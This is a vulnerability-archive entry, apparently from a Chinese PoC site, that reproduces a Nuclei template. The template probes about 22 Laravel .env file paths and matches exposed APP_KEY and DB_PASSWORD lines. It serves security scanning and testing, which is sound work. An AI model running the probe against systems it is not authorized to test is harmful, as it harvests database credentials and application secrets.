---
title: 'laravel-env: Laravel - Sensitive Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: laravel
product: laravel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/laravel-env.yaml
biupoc_url: https://poc.biu.life/ti/MZLkMi0sap5j58th3Xy30cHObd99nPR-N11au9X4cpcv251sA-VBU-47HVo8S4AGC2AHP_rRaj2ccmE_6_pN1I6iRW2z8_tlOvg
references:
- https://www.akto.io/test/laravel-sensitive-information-disclosure
- https://nvd.nist.gov/vuln/detail/CVE-2017-16894
- https://medium.com/@rnando/protect-laravel-application-information-disclosure-part-1-bedb5a2bc039
- https://infosecwriteups.com/the-big-danger-with-laravel-env-file-403ca60aaf14
- https://dev.to/pentest_testing_corp/prevent-sensitive-data-exposure-in-laravel-best-practices-169k
- https://github.com/laravel/framework/issues/3914
- https://pentest-testing-corp.medium.com/prevent-sensitive-data-exposure-in-laravel-a-comprehensive-guideprevent-sensitive-data-exposure-in-552b4c75e6fd
---

# laravel-env: Laravel - Sensitive Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MZLkMi0sap5j58th3Xy30cHObd99nPR-N11au9X4cpcv251sA-VBU-47HVo8S4AGC2AHP_rRaj2ccmE_6_pN1I6iRW2z8_tlOvg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：laravel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Laravel .env file was discovered, which stores sensitive information like database credentials and tokens. It should not be publicly accessible.

## PoC

```yaml
id: laravel-env

info:
  name: Laravel - Sensitive Information Disclosure
  author: pxmme1337,dwisiswant0,geeknik,emenalf,adrianmf
  severity: high
  description: |
    A Laravel .env file was discovered, which stores sensitive information like database credentials and tokens. It should not be publicly accessible.
  reference:
    - https://laravel.com/docs/master/configuration#environment-configuration
    - https://stackoverflow.com/questions/38331397/how-to-protect-env-file-in-laravel
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 22
  tags: config,exposure,laravel,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/.env"
        - "/.env.bak"
        - "/.env.dev"
        - "/.env.dev.local"
        - "/.env.development.local"
        - "/.env.prod"
        - "/.env.prod.local"
        - "/.env.production"
        - "/.env.production.local"
        - "/.env.local"
        - "/.env.example"
        - "/.env.stage"
        - "/.env.live"
        - "/.env.backup"
        - "/.env.save"
        - "/.env.old"
        - "/.env.www"
        - "/.env_1"
        - "/.env_sample"
        - "/.env.{{DN}}"
        - "/.env.{{SD}}"
        - "/api/.env"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "(?mi)^APP_(NAME|ENV|KEY|DEBUG|URL|PASSWORD)="
          - "(?mi)^DB_(HOST|PASSWORD|DATABASE)="
        condition: or

      - type: dsl
        dsl:
          - "!contains(tolower(content_type), 'text/html')"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201fe182bc5b716fb15cc168d7ca597178c6dd0bba60f826aae4f3490d6b566044022100f50021648bb38e51bdaff1a5d18e5f18edf95d280604b77da04d368e08fa9579:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_laravel-env-laravel-sensitive-information-disclosure.yaml`](../../pocs/2025/2025_laravel-env-laravel-sensitive-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/laravel-env.yaml
- https://www.akto.io/test/laravel-sensitive-information-disclosure
- https://nvd.nist.gov/vuln/detail/CVE-2017-16894
- https://medium.com/@rnando/protect-laravel-application-information-disclosure-part-1-bedb5a2bc039
- https://infosecwriteups.com/the-big-danger-with-laravel-env-file-403ca60aaf14
- https://dev.to/pentest_testing_corp/prevent-sensitive-data-exposure-in-laravel-best-practices-169k
- https://github.com/laravel/framework/issues/3914
- https://pentest-testing-corp.medium.com/prevent-sensitive-data-exposure-in-laravel-a-comprehensive-guideprevent-sensitive-data-exposure-in-552b4c75e6fd
